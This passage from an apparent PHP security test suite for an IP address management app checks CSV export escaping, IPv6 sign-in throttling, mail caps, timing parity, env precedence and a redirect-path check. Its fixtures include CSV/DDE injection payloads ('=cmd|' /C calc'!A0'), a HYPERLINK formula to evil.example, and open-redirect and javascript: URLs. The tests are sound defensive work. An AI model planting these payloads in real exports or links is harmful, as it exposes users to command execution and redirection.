        if ($path === '/api/audit/export?format=csv&days=1') {
            $ok(str_contains($r['body'], '"\'' . str_replace('"', '""', $leak) . '"'), 'the failed sign-in username is in the audit export as text, with a leading apostrophe');
        }
        if ($path === '/api/export/all?format=csv') {
            $row = array_values(preg_grep('/"192\.0\.2\.20"/', $lines))[0] ?? '';
            $cells = str_getcsv($row, ',', '"', '');
            $ok(($cells[3] ?? null) === 'web",=HYPERLINK("https://evil.example/"&C3),"x' && ($cells[7] ?? null) === "'=cmd|' /C calc'!A0", 'the full export keeps the hostname in one cell and neutralises the notes: ' . substr($row, 0, 200));
        }
    }
    $r = $s->req('GET', "/api/export/subnet/{$subnetId}?format=json");
    $ok($r['status'] === 200 && ($r['json']['ips'][19]['notes'] ?? null) === "=cmd|' /C calc'!A0", 'JSON exports keep the stored values unchanged');
    if (class_exists(\App\Support\Csv::class)) {
        $ok(\App\Support\Csv::row(['-12', '3.5', '=1+1', '+1', '-1+2', '@x', "\tx", "a\nb", 'say "hi"', null, 7]) === '"-12","3.5","\'=1+1","\'+1","\'-1+2","\'@x","\'' . "\t" . 'x","a b","say ""hi""","","7"', 'Csv::row(): numbers stay numbers, formulas become text, quotes doubled, line breaks folded');
    } else {
        $ok(false, 'there is no shared CSV writer (App\Support\Csv)');
    }
});

// ---------------------------------------------------------------------------------------------
$section('5. Sign-in throttles count an IPv6 client by its /64', static function () use ($ok, $client, $base, $resetThrottle): void {
    $resetThrottle();
    $try = static fn (string $ip) => $client($base)->login('v6-target', 'wrong-password', ["X-Forwarded-For: {$ip}"])['status'];
    for ($i = 1; $i <= 5; $i++) {
        $try("2001:db8:5::{$i}");
    }
    $ok($try('2001:db8:5::99') === 429, 'after 5 failures from addresses inside 2001:db8:5::/64 another address there is locked');
    $ok($try('2001:db8:5:0:ffff::1') === 429, 'anywhere in that /64');
    $ok($try('2001:db8:6::1') === 401, 'the next /64 is not');
    $resetThrottle();
    for ($i = 1; $i <= 5; $i++) {
        $try('192.0.2.1');
    }
    $ok($try('192.0.2.1') === 429 && $try('192.0.2.2') === 401, 'IPv4 is counted per address as before');
    $resetThrottle();
});

// ---------------------------------------------------------------------------------------------
$section('6. Verification mail through the Main SMTP is capped per organisation and per address', static function () use ($ok, $q, $tB, $signedIn, $base, $hostB, $mainSink, $mails, $resetThrottle): void {
    $resetThrottle();
    $b = $signedIn($base, 'badmin', $hostB);
    $before = $mails($mainSink);
    $statuses = [];
    for ($i = 1; $i <= 33; $i++) {
        $r = $b->req('POST', '/api/users', ['username' => "spam-{$i}-Your-account-is-locked", 'password' => 'secret-pass-1', 'role' => 'viewer', 'email' => "victim{$i}@example.net"]);
        $statuses[] = $r['json']['verification']['status'] ?? $r['status'];
    }
    $sent = $mails($mainSink) - $before;
    $ok($sent === 30 && array_count_values(array_map('strval', $statuses))['limited'] === 3, "33 new users with addresses: 30 mails, then 'limited' ({$sent} sent; " . json_encode(array_count_values(array_map('strval', $statuses))) . ')');
    $ok((int) $q("SELECT COUNT(*) FROM audit_log WHERE tenant_id = ? AND action = 'auth.email_verification_limited'", [$tB])->fetchColumn() === 3, 'each refused mail is audited in the tenant');
    $resetThrottle();
    $before = $mails($mainSink);
    for ($i = 1; $i <= 5; $i++) {
        $b->req('POST', '/api/users', ['username' => "same-{$i}", 'password' => 'secret-pass-1', 'role' => 'viewer', 'email' => 'Same.Victim@example.net']);
    }
    $ok($mails($mainSink) - $before === 3, 'one address gets at most 3 verification mails an hour (' . ($mails($mainSink) - $before) . ')');
    $resetThrottle();
});

// ---------------------------------------------------------------------------------------------
$section('7. An unknown username takes as long to refuse as a known one', static function () use ($ok, $tA): void {
    $time = static function (string $user): float {
        $t = microtime(true);
        Tenant::run($GLOBALS['tA'] ?? 1, static fn () => Auth::attempt($user, 'wrong-password', 'test'));
        return microtime(true) - $t;
    };
    $GLOBALS['tA'] = $tA;
    $median = static function (array $xs): float {
        sort($xs);
        return $xs[intdiv(count($xs), 2)];
    };
    $known = [];
    $unknown = [];
    for ($i = 0; $i < 9; $i++) {
        $known[] = $time('bob');
        $unknown[] = $time('nobody-' . bin2hex(random_bytes(4)));
    }
    [$k, $u] = [$median($known), $median($unknown)];
    $ok($u >= 0.6 * $k, sprintf('median refusal: known user of another tenant %.1f ms, unknown %.1f ms', $k * 1000, $u * 1000));
});

// ---------------------------------------------------------------------------------------------
$section('8. The process environment beats .env under php -S, the CLI and PHP-FPM', static function () use ($ok, $root, $tmp, $php, $freePort, $waitPort, &$procs): void {
    $inst = "{$tmp}/install";
    @mkdir("{$inst}/public", 0700, true);
    copy("{$root}/bootstrap.php", "{$inst}/bootstrap.php");
    symlink("{$root}/vendor", "{$inst}/vendor");
    file_put_contents("{$inst}/public/probe.php", '<?php require __DIR__ . "/../bootstrap.php"; header("Content-Type: application/json"); echo json_encode(["db" => env("DB_DATABASE"), "debug" => env("APP_DEBUG"), "guard" => App\Support\TenantGuard::mode(), "loopback" => App\Hypervisor\Egress::allowLoopback(), "display_errors" => ini_get("display_errors"), "sapi" => PHP_SAPI]);');
    $dotenv = "DB_DATABASE=fromdotenv\nAPP_DEBUG=true\nTENANT_GUARD=log\nHYPERVISOR_ALLOW_LOOPBACK=true\n";
    $process = ['DB_DATABASE' => 'fromenv', 'APP_DEBUG' => 'false', 'TENANT_GUARD' => 'enforce', 'HYPERVISOR_ALLOW_LOOPBACK' => 'false'];
    $expectProcess = ['db' => 'fromenv', 'debug' => false, 'guard' => 'enforce', 'loopback' => false, 'display_errors' => '0'];
    $expectDotenv = ['db' => 'fromdotenv', 'debug' => true, 'guard' => 'log', 'loopback' => true, 'display_errors' => '1'];
    $pick = static fn (?array $r) => $r === null ? null : array_intersect_key($r, $expectProcess);
    $serve = static function (array $env) use ($inst, $freePort, $waitPort, &$procs): ?array {
        $port = $freePort();
        $p = proc_open([PHP_BINARY, '-S', "127.0.0.1:{$port}", '-t', "{$inst}/public"], [0 => ['file', '/dev/null', 'r'], 1 => ['file', '/dev/null', 'a'], 2 => ['file', '/dev/null', 'a']], $pp, $inst, $env + ['PATH' => (string) getenv('PATH')]);
        $procs[] = $p;
        $waitPort($port);
        $body = @file_get_contents("http://127.0.0.1:{$port}/probe.php");
        proc_terminate($p);
        return json_decode((string) $body, true);
    };
    $cli = static function (array $env) use ($php, $inst): ?array {
        [, $out] = $php(['public/probe.php'], $env, null, $inst);
        return json_decode((string) preg_replace('/^.*?(\{.*\})\s*$/s', '$1', $out), true);
    };

    file_put_contents("{$inst}/.env", $dotenv);
    $r = $serve($process);
    $ok($pick($r) === $expectProcess, 'php -S: exported values win over a conflicting .env: ' . json_encode($r));
    $r = $cli($process);
    $ok($pick($r) === $expectProcess, 'CLI: exported values win over .env: ' . json_encode($r));
    $r = $serve([]);
    $ok($pick($r) === $expectDotenv, 'php -S: with nothing exported, .env still applies: ' . json_encode($r));
    unlink("{$inst}/.env");
    $r = $cli(['APP_DEBUG' => 'true']);
    $ok(($r['display_errors'] ?? null) === '1' && ($r['debug'] ?? null) === true, 'CLI without .env: an exported APP_DEBUG=true turns display_errors on: ' . json_encode($r));

    $fpm = trim((string) shell_exec('command -v php-fpm8.3 php-fpm 2>/dev/null | head -n1'));
    $fcgi = trim((string) shell_exec('command -v cgi-fcgi 2>/dev/null'));
    if ($fpm === '' || $fcgi === '') {
        fwrite(STDERR, "PHP-FPM check SKIPPED: php-fpm or cgi-fcgi (libfcgi-bin) is not installed\n");
        return;
    }
    file_put_contents("{$inst}/.env", $dotenv);
    $sock = "{$inst}/fpm.sock";
    $pool = "[global]\npid = {$inst}/fpm.pid\nerror_log = {$inst}/fpm.log\ndaemonize = no\n[www]\nlisten = {$sock}\npm = static\npm.max_children = 1\nclear_env = yes\n";
    foreach ($process as $k => $v) {
        $pool .= "env[{$k}] = \"{$v}\"\n";
    }
    file_put_contents("{$inst}/fpm.conf", $pool);
    $p = proc_open([$fpm, '-y', "{$inst}/fpm.conf", '-F'], [0 => ['file', '/dev/null', 'r'], 1 => ['file', "{$inst}/fpm.out", 'a'], 2 => ['file', "{$inst}/fpm.out", 'a']], $pp, $inst, ['PATH' => (string) getenv('PATH')]);
    $procs[] = $p;
    for ($i = 0; $i < 50 && !file_exists($sock); $i++) {
        usleep(100_000);
    }
    $out = (string) shell_exec('env -i SCRIPT_FILENAME=' . escapeshellarg("{$inst}/public/probe.php") . ' REQUEST_METHOD=GET ' . escapeshellarg($fcgi) . ' -bind -connect ' . escapeshellarg($sock) . ' 2>&1');
    proc_terminate($p);
    $r = json_decode((string) preg_replace('/^.*?(\{.*\})\s*$/s', '$1', $out), true);
    $ok($pick($r) === $expectProcess && ($r['sapi'] ?? '') === 'fpm-fcgi', 'PHP-FPM with pool env[...]: the pool values win over .env: ' . json_encode($r ?? substr($out, -300)) . ' ' . substr((string) @file_get_contents("{$inst}/fpm.out") . (string) @file_get_contents("{$inst}/fpm.log"), -400));
});

// ---------------------------------------------------------------------------------------------
$section('9. The data-href and alert-link path check', static function () use ($ok, $root, $tmp): void {
    $app = (string) file_get_contents("{$root}/public/assets/app.js");
    $alerts = (string) file_get_contents("{$root}/public/assets/pages/alerts.js");
    $fn = preg_match('/^function isLocalPath\(.*?^\}$/ms', $app, $m) ? $m[0] : '';
    $hrefCheck = preg_match('/if \((.+?)\) window\.location = href;/', $app, $m) ? $m[1] : 'false';
    $alertCheck = preg_match('/function titleHtml\(t, url\) \{\s*return (.+?) \? `<a/s', $alerts, $m) ? $m[1] : 'false';
    $cases = ['/ip/detail?id=5' => true, '/subnets/detail?id=2#scanning' => true, '/' => true, '//evil.example/x' => false, '/\\evil.example' => false, "/\t/evil.example/x" => false, "/\n/evil.example/x" => false, "/\r/evil.example" => false, "/x\\y" => false, "/\x00/evil" => false, 'https://evil.example/' => false, 'javascript:alert(1)' => false, '' => false];
    $js = "const location = { origin: 'http://ipam.example.com' };\n{$fn}\nconst cases = " . json_encode(array_keys($cases)) . ";\n"
        . "const href1 = (href) => !!({$hrefCheck});\nconst href2 = (url) => !!({$alertCheck});\n"
        . "console.log(JSON.stringify(cases.map(h => [href1(h), href2(h), (() => { try { return new URL(h, 'http://ipam.example.com').host; } catch (e) { return null; } })()])));\n";
    file_put_contents("{$tmp}/linkcheck.js", $js);
    $res = json_decode((string) shell_exec('node ' . escapeshellarg("{$tmp}/linkcheck.js") . ' 2>&1'), true);
    $ok(is_array($res), 'the check runs in Node');
    foreach (array_keys($cases) as $i => $href) {
        [$a, $b, $host] = $res[$i] ?? [null, null, null];
        $want = $cases[$href];
        $ok($a === $want && $b === $want, sprintf('%s: data-href %s, alert link %s (want %s; the browser would go to host %s)', json_encode($href), var_export($a, true), var_export($b, true), var_export($want, true), var_export($host, true)));
    }
});

// ---------------------------------------------------------------------------------------------
$errors = [];
foreach (glob("{$tmp}/app-*.log") ?: [] as $log) {
    foreach (file($log) ?: [] as $line) {
        if (preg_match('/PHP (Fatal|Parse|Warning)/', $line)) {
            $errors[] = trim($line);
        }
    }
}
$ok($errors === [], 'no PHP fatal errors or warnings in the app logs: ' . implode(' | ', array_slice(array_unique($errors), 0, 5)));

if ($failures) {
    fwrite(STDOUT, "\nFAILED: " . count($failures) . " of {$checks} checks\n");
    exit(1);
}
fwrite(STDOUT, "\nPASS: {$checks} checks: SMTP egress and probe limits, re-authentication for credentials, CIDR cap, CSV writer, IPv6 /64 throttles, verification mail caps, sign-in timing, environment precedence, link check\n");
exit(0);
